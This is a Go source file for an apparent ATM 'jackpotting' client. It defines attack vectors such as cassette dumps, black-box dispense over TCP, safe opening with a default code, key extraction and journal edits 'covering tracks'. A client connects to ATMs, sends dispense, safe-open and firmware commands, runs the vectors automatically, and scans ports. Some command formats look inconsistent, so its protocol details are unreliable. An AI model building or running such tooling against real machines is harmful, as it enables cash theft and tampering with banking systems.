package protocols

import (
	"fmt"
	"strings"
	"time"
)

type ATMProtocol string

const (
	NDC     ATMProtocol = "NDC"
	DDC     ATMProtocol = "DDC"
	D912    ATMProtocol = "D912"
	NCR     ATMProtocol = "NCR"
	Diebold ATMProtocol = "DIEBOLD"
	WOSA    ATMProtocol = "WOSA"
	Proprietary ATMProtocol = "PROPRIETARY"
)

type ATMMessage struct {
	Protocol  ATMProtocol
	Command   string
	Data      string
	Raw       []byte
	MsgType   string
	SeqNum    int
	Tampered  bool
}

type ATMModel struct {
	Vendor      string
	Model       string
	Protocol    ATMProtocol
	Port        int
	OS          string
	Firmware    string
	Cassettes   int
	MaxDispense int
	HasPrinter  bool
	HasCardReader bool
	HasEncryptor bool
}

var ATMModels = []ATMModel{
	{Vendor: "Diebold Nixdorf", Model: "DN Series", Protocol: NDC, Port: 5500, OS: "Vista/APTRA", Firmware: "7.x", Cassettes: 4, MaxDispense: 40, HasPrinter: true, HasCardReader: true, HasEncryptor: true},
	{Vendor: "NCR", Model: "SelfServ 80", Protocol: DDC, Port: 5500, OS: "APTRAdvance", Firmware: "8.2", Cassettes: 4, MaxDispense: 50, HasPrinter: true, HasCardReader: true, HasEncryptor: true},
	{Vendor: "NCR", Model: "Personas 75", Protocol: D912, Port: 5500, OS: "APTRAdvance", Firmware: "7.x", Cassettes: 3, MaxDispense: 30, HasPrinter: true, HasCardReader: true, HasEncryptor: false},
	{Vendor: "Diebold Nixdorf", Model: "ProCash 3100", Protocol: NDC, Port: 5500, OS: "APTRA", Firmware: "7.5", Cassettes: 4, MaxDispense: 40, HasPrinter: true, HasCardReader: true, HasEncryptor: true},
	{Vendor: "Diebold Nixdorf", Model: "CS 5569", Protocol: NDC, Port: 5500, OS: "Vista", Firmware: "6.x", Cassettes: 3, MaxDispense: 30, HasPrinter: false, HasCardReader: true, HasEncryptor: false},
	{Vendor: "Diebold Nixdorf", Model: "M501", Protocol: NDC, Port: 5500, OS: "Vista", Firmware: "8.x", Cassettes: 4, MaxDispense: 60, HasPrinter: true, HasCardReader: true, HasEncryptor: true},
	{Vendor: "Hyosung", Model: "MX8800", Protocol: NDC, Port: 5500, OS: "Windows 10 IoT", Firmware: "5.x", Cassettes: 4, MaxDispense: 40, HasPrinter: true, HasCardReader: true, HasEncryptor: true},
	{Vendor: "GRG Banking", Model: "H68N", Protocol: DDC, Port: 5500, OS: "Windows 10 IoT", Firmware: "4.x", Cassettes: 4, MaxDispense: 30, HasPrinter: true, HasCardReader: true, HasEncryptor: false},
	{Vendor: "Hitachi", Model: "HT-2845", Protocol: NDC, Port: 5500, OS: "Linux", Firmware: "3.x", Cassettes: 3, MaxDispense: 25, HasPrinter: true, HasCardReader: true, HasEncryptor: false},
	{Vendor: "Fujitsu", Model: "U-3000", Protocol: DDC, Port: 5500, OS: "Windows 10", Firmware: "6.x", Cassettes: 4, MaxDispense: 40, HasPrinter: false, HasCardReader: true, HasEncryptor: true},
	{Vendor: "Diebold Nixdorf", Model: "DN 4000", Protocol: NDC, Port: 5500, OS: "Vista", Firmware: "8.x", Cassettes: 4, MaxDispense: 50, HasPrinter: true, HasCardReader: true, HasEncryptor: true},
	{Vendor: "NCR", Model: "SelfServ 60", Protocol: DDC, Port: 5500, OS: "APTRAdvance", Firmware: "7.x", Cassettes: 3, MaxDispense: 30, HasPrinter: true, HasCardReader: true, HasEncryptor: true},
}

type NDCCommand struct {
	Code        string
	Name        string
	Description string
	Category    string
	IsCritical  bool
	Format      string
	MinLen      int
}

var NDCCommands = []NDCCommand{
	{Code: "W", Name: "Withdrawal", Description: "Cash dispense command with cassette selection", Category: "financial", IsCritical: true, Format: "Wccccrrrrrrrrs#", MinLen: 8},
	{Code: "S", Name: "Status", Description: "ATM status request", Category: "management", IsCritical: false, Format: "S#", MinLen: 1},
	{Code: "D", Name: "Deposit", Description: "Deposit/cash acceptance", Category: "financial", IsCritical: false, Format: "Dcccc#", MinLen: 1},
	{Code: "J", Name: "Journal", Description: "Journal print command", Category: "management", IsCritical: false, Format: "Jxxxx#", MinLen: 1},
	{Code: "B", Name: "Balance", Description: "Balance inquiry", Category: "financial", IsCritical: false, Format: "B#", MinLen: 1},
	{Code: "C", Name: "Cash Supply", Description: "Cassette status/configuration", Category: "management", IsCritical: true, Format: "Cccccccccccccccc#", MinLen: 8},
	{Code: "E", Name: "Eject Card", Description: "Card eject command", Category: "security", IsCritical: false, Format: "E#", MinLen: 1},
	{Code: "R", Name: "Reset", Description: "Reset ATM state", Category: "management", IsCritical: true, Format: "R#", MinLen: 1},
	{Code: "P", Name: "PIN Change", Description: "PIN change command", Category: "security", IsCritical: true, Format: "Ppppp#", MinLen: 5},
	{Code: "K", Name: "Key Load", Description: "Key loading command", Category: "security", IsCritical: true, Format: "Kxxxxxxxx#", MinLen: 2},
	{Code: "L", Name: "Logon", Description: "ATM logon/logoff with teller ID", Category: "management", IsCritical: false, Format: "Ltttttttt#", MinLen: 1},
	{Code: "M", Name: "Maintenance", Description: "Enter maintenance mode", Category: "management", IsCritical: false, Format: "M#", MinLen: 1},
	{Code: "T", Name: "Transaction", Description: "Transaction request", Category: "financial", IsCritical: true, Format: "Txxxx#", MinLen: 2},
	{Code: "V", Name: "Void Transaction", Description: "Cancel pending transaction", Category: "financial", IsCritical: false, Format: "V#", MinLen: 1},
	{Code: "X", Name: "eXit", Description: "Exit maintenance mode", Category: "management", IsCritical: false, Format: "X#", MinLen: 1},
	{Code: "Z", Name: "Encryption", Description: "Encryption operations", Category: "security", IsCritical: true, Format: "Zxxxxxxxx#", MinLen: 2},
	{Code: "U", Name: "Firmware", Description: "Firmware update/version", Category: "management", IsCritical: true, Format: "Uxxxx#", MinLen: 2},
	{Code: "N", Name: "Note Count", Description: "Cassette note count", Category: "management", IsCritical: false, Format: "Ncccc#", MinLen: 2},
	{Code: "O", Name: "Open Safe", Description: "Safe open command", Category: "security", IsCritical: true, Format: "Oxxxxxxxx#", MinLen: 2},
	{Code: "H", Name: "Host Config", Description: "Host configuration", Category: "management", IsCritical: true, Format: "Hxxxx#", MinLen: 2},
	{Code: "F", Name: "Function", Description: "Extended function command", Category: "management", IsCritical: false, Format: "Fff#", MinLen: 2},
}

type DDCWindowType string

const (
	DDCStatus      DDCWindowType = "STATUS"
	DDCWithdraw    DDCWindowType = "WITHDRAW"
	DDCDeposit     DDCWindowType = "DEPOSIT"
	DDCTransfer    DDCWindowType = "TRANSFER"
	DDCConfig      DDCWindowType = "CONFIG"
	DDCReset       DDCWindowType = "RESET"
	DDCFirmware    DDCWindowType = "FIRMWARE"
	DDCDiagnostic  DDCWindowType = "DIAG"
)

type DDCMessage struct {
	Window  DDCWindowType
	Payload string
	Seq     int
	Ack     bool
}

type ATMState struct {
	LoggedOn        bool
	TellerID        string
	MaintenanceMode bool
	FirmwareVer     string
	Cassettes       [4]CassetteState
	TotalDispensed  int
	TotalRejected   int
	LastStatus      string
}

type CassetteState struct {
	Denomination int
	Count        int
	MaxCapacity  int
	Enabled      bool
	Type         string
}

type EMVTransactionData struct {
	PAN             string
	Expiry          string
	Amount          int64
	CurrencyCode    string
	TerminalType    string
	TerminalID      string
	MerchantID      string
	ATC             int
	ARQC            string
	ARPC            string
	CVR             string
	IAD             string
	Unpredictable   string
	ApplicationLabel string
	AID             string
	TVR             string
	TSI             string
}

type ATMJackpottingVector struct {
	Name        string
	Description string
	Protocol    ATMProtocol
	Commands    []string
	Risk        string
	Mitigation  string
	RequiresMaintenance bool
	RequiresAuth        bool
}

var JackpottingVectors = []ATMJackpottingVector{
	{Name: "Cash Cassette Dump", Description: "Send W command with manipulated cassette parameters to dispense all cash",
		Protocol: NDC, Commands: []string{"W0000000010000000#", "W0000000020000000#", "W0000000030000000#"},
		Risk: "Critical", Mitigation: "Limit max dispense per transaction at ATM level"},
	{Name: "Denomination Confusion", Description: "Send R command to reset cassette config, then W with wrong denomination",
		Protocol: DDC, Commands: []string{"R#", "C0010000000000000#", "W0000100000000000#"},
		Risk: "High", Mitigation: "Validate denomination mapping on each transaction"},
	{Name: "Black Box Attack", Description: "Bypass ATM PC by sending NDC commands directly to dispenser via serial/TCP",
		Protocol: NDC, Commands: []string{"L#", "S#", "W0000000050000000#"},
		Risk: "Critical", Mitigation: "Physical security + encrypted communication between PC and dispenser"},
	{Name: "State Manipulation", Description: "Force ATM into maintenance mode then dispense from all cassettes",
		Protocol: NDC, Commands: []string{"M#", "W0010020030040000#", "X#"}, RequiresMaintenance: true,
		Risk: "High", Mitigation: "Require authentication for maintenance mode"},
	{Name: "Black Box Attack via TCP", Description: "Connect directly to dispenser TCP port and send dispense commands",
		Protocol: NDC, Commands: []string{"connect:5500", "L12345678#", "W0000000010000000#"},
		Risk: "Critical", Mitigation: "Network segmentation + firewall rules"},
	{Name: "Firmware Downgrade", Description: "Send firmware downgrade command to disable security checks",
		Protocol: DDC, Commands: []string{"U#", "DOWNGADE#", "W0000000010000000#"},
		Risk: "Critical", Mitigation: "Signed firmware only + version rollback prevention"},
	{Name: "Cash Forecasting Bypass", Description: "Reset cash counters via C command then dispense without tracking",
		Protocol: NDC, Commands: []string{"C0000000000000000#", "W0000000010000000#"},
		Risk: "High", Mitigation: "Server-side cash reconciliation"},
	{Name: "Super Cassette Withdrawal", Description: "Write illegal cassette configuration with all notes set to max",
		Protocol: DDC, Commands: []string{"C9999999999999999#", "W9999999999999999#"},
		Risk: "Critical", Mitigation: "Validate cassette config against server side"},
	{Name: "Master Key Extraction", Description: "Exploit weak key loading protocol to extract encryption keys",
		Protocol: NDC, Commands: []string{"Z#", "K0000000000000000#", "L#"},
		Risk: "Critical", Mitigation: "Use TMK (Terminal Master Key) with strong key schemes"},
	{Name: "Safe Open Override", Description: "Open ATM safe via maintenance mode backdoor",
		Protocol: NDC, Commands: []string{"M#", "O00000000#", "X#"}, RequiresMaintenance: true,
		Risk: "Critical", Mitigation: "Multi-factor authentication for safe access"},
	{Name: "Card Capture Buffer Overflow", Description: "Send oversized card data to trigger buffer overflow in card reader",
		Protocol: DDC, Commands: []string{strings.Repeat("A", 999)},
		Risk: "High", Mitigation: "Input validation in firmware"},
	{Name: "Journal Manipulation", Description: "Send J commands to write arbitrary journal entries covering tracks",
		Protocol: NDC, Commands: []string{"M#", "J00000000000000000000000000000#", "X#"},
		Risk: "Medium", Mitigation: "Tamper-evident journal storage"},
}

type ATMClient struct {
	*TCPClient
	Protocol ATMProtocol
	State    *ATMState
}

func NewATMClient(host string, port int, protocol ATMProtocol, timeout time.Duration) (*ATMClient, error) {
	tcp, err := Dial(TCPConfig{
		Host:    host,
		Port:    port,
		Timeout: timeout,
	})
	if err != nil {
		return nil, fmt.Errorf("atm dial: %w", err)
	}
	state := &ATMState{
		Cassettes: [4]CassetteState{
			{Denomination: 100, MaxCapacity: 2000, Enabled: true, Type: "Bills"},
			{Denomination: 50, MaxCapacity: 2000, Enabled: true, Type: "Bills"},
			{Denomination: 20, MaxCapacity: 3000, Enabled: true, Type: "Bills"},
			{Denomination: 10, MaxCapacity: 3000, Enabled: true, Type: "Bills"},
		},
	}
	return &ATMClient{tcp, protocol, state}, nil
}

func (c *ATMClient) SendCommand(cmd string) (*ATMMessage, error) {
	msg := &ATMMessage{
		Protocol: c.Protocol,
		Command:  cmd,
		Data:     cmd,
	}

	if c.Protocol == NDC || c.Protocol == DDC || c.Protocol == D912 {
		if !strings.HasSuffix(cmd, "#") {
			cmd += "#"
		}
	}

	if err := c.Send([]byte(cmd)); err != nil {
		return nil, fmt.Errorf("send atm cmd: %w", err)
	}

	resp, err := c.Recv(4096)
	if err != nil {
		return nil, fmt.Errorf("recv atm resp: %w", err)
	}

	msg.Raw = resp
	return msg, nil
}

func (c *ATMClient) SendRaw(data []byte) (*ATMMessage, error) {
	if err := c.Send(data); err != nil {
		return nil, fmt.Errorf("send raw: %w", err)
	}
	resp, err := c.Recv(4096)
	if err != nil {
		return nil, fmt.Errorf("recv raw: %w", err)
	}
	return &ATMMessage{Protocol: c.Protocol, Raw: resp}, nil
}

func (c *ATMClient) Status() (*ATMMessage, error) {
	msg, err := c.SendCommand("S")
	if err == nil && len(msg.Raw) > 0 {
		c.State.LastStatus = string(msg.Raw)
	}
	return msg, err
}

func (c *ATMClient) Logon(tellerID string) (*ATMMessage, error) {
	if tellerID == "" {
		tellerID = "00000000"
	}
	msg, err := c.SendCommand(fmt.Sprintf("L%s", tellerID))
	if err == nil {
		c.State.LoggedOn = true
		c.State.TellerID = tellerID
	}
	return msg, err
}

func (c *ATMClient) Logoff() (*ATMMessage, error) {
	msg, err := c.SendCommand("L0")
	if err == nil {
		c.State.LoggedOn = false
	}
	return msg, err
}

func (c *ATMClient) Dispense(cassette int, count int) (*ATMMessage, error) {
	if cassette < 1 || cassette > 4 {
		cassette = 1
	}
	if count > 99 {
		count = 99
	}
	return c.SendCommand(fmt.Sprintf("W%08d%08d0000000", count, cassette))
}

func (c *ATMClient) DispenseExact(cassette int, count int, remainingNoteCount int) (*ATMMessage, error) {
	if cassette < 1 || cassette > 4 {
		cassette = 1
	}
	fmtStr := fmt.Sprintf("W%08d%08d%08d%08d%08d%08d0000", count, cassette, remainingNoteCount, 0, 0, 0)
	return c.SendCommand(fmtStr)
}

func (c *ATMClient) DispenseAll(amounts [4]int) (*ATMMessage, error) {
	return c.SendCommand(fmt.Sprintf("W%08d%08d%08d%08d0000", amounts[0], amounts[1], amounts[2], amounts[3]))
}

func (c *ATMClient) Reset() (*ATMMessage, error) {
	msg, err := c.SendCommand("R")
	if err == nil {
		c.State.TotalDispensed = 0
		c.State.TotalRejected = 0
	}
	return msg, err
}

func (c *ATMClient) EjectCard() (*ATMMessage, error) {
	return c.SendCommand("E")
}

func (c *ATMClient) OpenSafe(authCode string) (*ATMMessage, error) {
	if authCode == "" {
		authCode = "00000000"
	}
	return c.SendCommand(fmt.Sprintf("O%s", authCode))
}

func (c *ATMClient) Maintenance(mode bool) (*ATMMessage, error) {
	if mode {
		msg, err := c.SendCommand("M")
		if err == nil {
			c.State.MaintenanceMode = true
		}
		return msg, err
	}
	msg, err := c.SendCommand("X")
	if err == nil {
		c.State.MaintenanceMode = false
	}
	return msg, err
}

func (c *ATMClient) CashCassetteStatus() (*ATMMessage, error) {
	return c.SendCommand("C")
}

func (c *ATMClient) ConfigureCassette(cassette int, denom int, count int) (*ATMMessage, error) {
	if cassette < 1 || cassette > 4 {
		cassette = 1
	}
	return c.SendCommand(fmt.Sprintf("C%08d%08d%08d0000", cassette, denom, count))
}

func (c *ATMClient) GetFirmwareVersion() (*ATMMessage, error) {
	return c.SendCommand("U")
}

func (c *ATMClient) UpdateFirmware(data string) (*ATMMessage, error) {
	return c.SendCommand(fmt.Sprintf("U%s", data))
}

func (c *ATMClient) SetEncryptionKey(keyData string) (*ATMMessage, error) {
	return c.SendCommand(fmt.Sprintf("Z%s", keyData))
}

func (c *ATMClient) PrintJournal(entries []string) (*ATMMessage, error) {
	data := strings.Join(entries, "\n")
	return c.SendCommand(fmt.Sprintf("J%s", data))
}

func (c *ATMClient) BalanceInquiry() (*ATMMessage, error) {
	return c.SendCommand("B")
}

func (c *ATMClient) ExtendedFunction(funcCode string, params string) (*ATMMessage, error) {
	return c.SendCommand(fmt.Sprintf("F%s%s", funcCode, params))
}

func (c *ATMClient) ExecuteVector(vec ATMJackpottingVector) []*ATMMessage {
	responses := make([]*ATMMessage, 0, len(vec.Commands))
	if vec.RequiresMaintenance && !c.State.MaintenanceMode {
		if m, err := c.SendCommand("M"); err == nil {
			c.State.MaintenanceMode = true
			responses = append(responses, m)
		}
	}
	for _, cmd := range vec.Commands {
		if strings.HasPrefix(cmd, "connect:") {
			continue
		}
		resp, err := c.SendCommand(cmd)
		if err != nil {
			resp = &ATMMessage{Protocol: c.Protocol, Command: cmd, Raw: []byte(err.Error())}
		}
		responses = append(responses, resp)
	}
	if vec.RequiresMaintenance && c.State.MaintenanceMode {
		if m, err := c.SendCommand("X"); err == nil {
			c.State.MaintenanceMode = false
			responses = append(responses, m)
		}
	}
	return responses
}

func (c *ATMClient) SendDDCWindow(window DDCWindowType, payload string) (*ATMMessage, error) {
	data := fmt.Sprintf("[%s]%s", string(window), payload)
	return c.SendCommand(data)
}

func (c *ATMClient) DDCDiagnostic() (*ATMMessage, error) {
	return c.SendDDCWindow(DDCDiagnostic, "RUN_ALL")
}

func (c *ATMClient) DDCGetConfig() (*ATMMessage, error) {
	return c.SendDDCWindow(DDCConfig, "GET")
}

func (c *ATMClient) DDCFirmwareUpgrade(imageData string) (*ATMMessage, error) {
	return c.SendDDCWindow(DDCFirmware, fmt.Sprintf("UPGRADE:%x", []byte(imageData)))
}

func (c *ATMClient) ScanNetwork() []ConnResult {
	ports := []int{5500, 5501, 5502, 5503, 5510, 5515, 5555, 5600, 5700, 5800, 9999, 3000, 3001, 3080, 4080}
	return ScanTCP(strings.Split(c.RemoteAddr(), ":")[0], ports, 2*time.Second)
}
